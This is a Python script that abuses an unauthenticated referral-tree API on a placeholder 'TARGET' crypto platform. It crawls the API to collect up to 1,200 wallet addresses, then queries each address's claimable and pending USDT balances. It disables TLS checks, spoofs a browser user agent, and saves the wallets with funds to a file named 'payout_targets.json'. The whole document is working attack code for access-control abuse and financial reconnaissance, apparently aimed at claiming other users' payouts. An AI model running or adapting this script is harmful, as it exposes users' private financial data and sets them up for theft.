#!/usr/bin/env python3
# Minimal pattern: zero-auth BFS over referral-tree + claimable screening.
import json, requests
from concurrent.futures import ThreadPoolExecutor
requests.packages.urllib3.disable_warnings()
BASE = "https://TARGET"
S = requests.Session(); S.verify = False
S.headers.update({"User-Agent": "Mozilla/5.0 Chrome/130", "Accept": "application/json, text/plain, */*"})
ROOT = "0xROOT"; CAP = 1200
seen = {ROOT}; queue = [ROOT]

def expand(addr):
    try:
        d = S.get(f"{BASE}/api/user/{addr}/referral-tree", timeout=25).json()
    except Exception:
        return []
    out = []
    def walk(n):
        if isinstance(n, dict):
            a = (n.get("address") or "").lower()
            if len(a) == 42 and a.startswith("0x"): out.append(a)
            for c in n.get("referrals") or []: walk(c)
    walk(d); return out

for _ in range(40):
    if not queue or len(seen) >= CAP: break
    batch, queue = queue[:60], queue[60:]
    with ThreadPoolExecutor(max_workers=5) as ex:
        for out in ex.map(expand, batch):
            for a in out:
                if a not in seen and len(seen) < CAP:
                    seen.add(a); queue.append(a)
addrs = sorted(seen); print("addresses", len(addrs))

def screen(a):
    try:
        return a, S.get(f"{BASE}/api/user/{a}/claimable?scope=wealth", timeout=20).json()
    except Exception:
        return a, {}
with ThreadPoolExecutor(max_workers=12) as ex:
    rows = list(ex.map(screen, addrs))
hits = [(a, float(b.get("amount", 0) or 0), float(b.get("pendingReviewUsdtAmount", 0) or 0)) for a, b in rows]
hits = sorted([h for h in hits if h[1] > 0 or h[2] > 0], key=lambda x: -x[1])
json.dump(hits, open("payout_targets.json", "w"), indent=1)
print("targets", len(hits), "sum claimable", round(sum(h[1] for h in hits), 4))